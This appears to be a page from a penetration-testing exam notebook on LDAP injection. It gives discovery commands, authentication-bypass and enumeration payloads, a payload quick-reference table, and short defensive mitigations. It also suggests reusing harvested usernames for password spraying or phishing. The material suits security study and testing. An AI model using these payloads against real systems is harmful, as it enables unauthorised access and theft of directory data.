# 09 — LDAP Injection
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ ENUM_HUB]]

> [!TLDR]
> **WHEN:** Web application uses LDAP for authentication or search, and input fields are not sanitized.
>
> **FLOW:** IDENTIFY LOGIN/SEARCH → INJECT WILDCARDS (`*`) → BYPASS AUTH → EXTRACT DATA
>
> **PRIMARY CHECKS:** `*`, `(cn=*)`, `(objectClass=*)`, Burp Suite Repeater
>
> **GOAL:** Bypass authentication logic or manipulate directory queries to access unauthorized data/users.

---

## 🎯 OBJECTIVE

Exploit improper input validation in LDAP queries to alter the logical structure of the search filter. This allows bypassing password checks, enumerating users, or extracting sensitive attributes from the directory.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Identify LDAP backend via Nmap/Web Scan
nmap -p 389,636 172.16.5.25
whatweb <TARGET_URL>

# Fuzz for LDAP errors
ffuf -u "http://172.16.5.25/login?user=FUZZ" -w ldap_chars.txt
```

## Manual

### Error-Based Detection

```text
# Inject special characters into login/search fields:
*
)
&
|
(

# Look for LDAP-specific errors in response:
"Bad search filter"
"Invalid DN syntax"
"Protocol error"
"Operations error"
```

> [!CHECK]
> **Look for:**
> - Verbose LDAP error messages revealing query structure.
> - Different responses for `*` vs `invalid_user`.
> - Applications known to use AD/LDAP auth (e.g., Jenkins, GitLab, custom portals).

---

# 🧭 02 — DECISION TREE

```text
                     LDAP-BACKED APP
                          │
                          ▼
                 Login/Search Form?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Test Wildcards    Check Other Inputs
              (*, (cn=*))       (API params, headers)
                    │           │
                    ▼           ▼
              Auth Bypass?      Error Disclosure?
                    │           │
                   YES          YES
                    │           │
                    ▼           ▼
              Access App      Map Query Structure
              Extract Info    Refine Payload
                    │           │
                    NO          NO
                    │           │
                    ▼           ▼
              Try Logic Ops   Not Vulnerable
              (|, &, !)
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Authentication Bypass

> [!WHEN]
> Application constructs query like: `(&(uid=$user)(userPassword=$pass))`

### CHECK

```text
# Normal login fails
user: admin | pass: wrong → "Invalid credentials"

# Wildcard test
user: * | pass: * → "Welcome" or different error
```

### EXPLOIT

```text
# Bypass password check entirely
Username: *)(uid=*))(|(uid=*
Password: anything

# Resulting query:
# (&(uid=*)(uid=*))(|(uid=*)(userPassword=anything))
# Always evaluates to TRUE
```

### VERIFY

Check if you are logged in as a specific user (often the first match) or a generic admin.

---

## Attack Vector 2 — User Enumeration & Data Extraction

> [!WHEN]
> Search functionality reflects results based on input.

### CHECK

```text
# Search for "a" returns 5 results
# Search for "*" returns 500 results → Wildcard works
```

### EXPLOIT

```text
# Enumerate all users
Search: (objectClass=user)

# Extract emails
Search: (mail=*)

# Blind extraction (character by character)
Search: (uid=admin*)(sn=A*)
# If true → last name starts with A
```

### NEXT

Use extracted usernames for **Password Spraying** or **Phishing**.

---

## Attack Vector 3 — Logical Operator Manipulation

> [!WHEN]
> Simple wildcards are filtered, but operators are not.

### EXPLOIT

```text
# OR injection (bypass filters)
Username: admin)(|(password=*))

# NOT injection (exclude unwanted results)
Search: (!(uid=guest))

# Nested AND/OR
Username: *)(|(uid=admin)(uid=root))
```

> [!WARNING]
> LDAP syntax is strict. Unbalanced parentheses will cause errors. Always count your `(` and `)`.

---

# 🧪 04 — VERIFICATION

After exploitation:

```text
# Verify bypass
- Am I logged in?
- Can I access admin panels?
- Does the page show "Powered by [Framework]"?

# Verify data extraction
- Did I get a list of emails/usernames?
- Are the results consistent across requests?
```

> [!SUCCESS]
> Confirmed unauthorized access or data leakage via manipulated LDAP query.

---

# 🧹 05 — CLEANUP

> [!WARNING]
> LDAP injection is typically read-only, but some apps allow write operations.

### Action
- Do not modify directory entries unless explicitly scoped.
- Clear browser cookies/sessions after testing.
- Document exact payloads used for reporting.

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
LDAP INJECTION
│
├── Detect (Errors/Wildcards)
├── Auth Bypass (*)
├── Logic Manipulation (|, &, !)
├── Data Extraction (objectClass=*)
└── Blind Enumeration (Char-by-char)
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal               | Payload                          |
| ------------------ | -------------------------------- |
| Auth Bypass        | `*)(uid=*))(\|(uid=*`            |
| List All Users     | `(objectClass=user)`             |
| List All Emails    | `(mail=*)`                       |
| OR Condition       | `\|(uid=admin)(uid=root)`        |
| NOT Condition      | `(!(uid=guest))`                 |
| Wildcard Test      | `*`                              |
| Close Parentheses  | `))))` (add until no error)      |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack Vector       | Detection              | Mitigation                     |
| -------------------- | ---------------------- | ------------------------------ |
| Auth Bypass          | Unexpected logins      | Parameterized LDAP queries     |
| Data Extraction      | High-volume searches   | Input validation / escaping    |
| Error Disclosure     | Verbose LDAP errors    | Generic error messages         |
| Logic Manipulation   | Malformed query logs   | Whitelist allowed characters   |

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]
> **LDAP injection is the SQLi of directory services.** It exploits trust in user input to rewrite query logic. Unlike SQLi, it rarely allows direct code execution—but it unlocks the identity layer, which is often more valuable.

> [!TLDR]
> **1. Find LDAP-backed input → 2. Test `*` and `()` → 3. Bypass Auth or Extract Data → 4. Validate Results → 5. Report.**

---

Next: **10_MSSQL**?

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ ENUM_HUB]]  ·  Manual home → [[README]]

